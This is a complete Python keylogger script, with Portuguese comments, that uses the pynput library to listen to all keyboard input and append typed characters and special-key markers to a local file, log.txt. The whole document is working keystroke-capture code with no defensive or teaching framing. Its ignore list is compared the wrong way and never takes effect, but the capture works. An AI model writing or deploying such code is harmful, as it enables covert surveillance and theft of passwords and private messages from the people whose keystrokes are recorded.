from pynput import keyboard
IGNORAR = [
    "Key.shift",
    "Key.shift_r",
    "Key.ctrl_l",
    "Key.ctrl_r",
    "Key.alt_l",
    "Key.alt_r",
    "Key.cmd",
    "Key.cmd_r",
    "Key.caps_lock",
    "Key.tab",
    "Key.enter",
    "Key.backspace",
    "Key.esc"]
def on_press(key):
   try:
    #se for tecla util ou normal
    with open("log.txt", "a", encoding="utf-8") as f:
        f.write(key.char)
   except AttributeError:
    #se for tecla especial     

    with open("log.txt", "a", encoding="utf-8") as f: 
          if key == keyboard.Key.space:
            f.write(" ")
          elif key == keyboard.Key.enter:
            f.write("\n")
          elif key == keyboard.Key.backspace:
            f.write("[BACKSPACE]")
          elif key == keyboard.Key.tab:
            f.write("\t")    
          elif key == keyboard.Key.esc:
            f.write("[ESC]")
          elif key in IGNORAR:
            pass   
          else:
            f.write(f"[{key}]")
with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
        
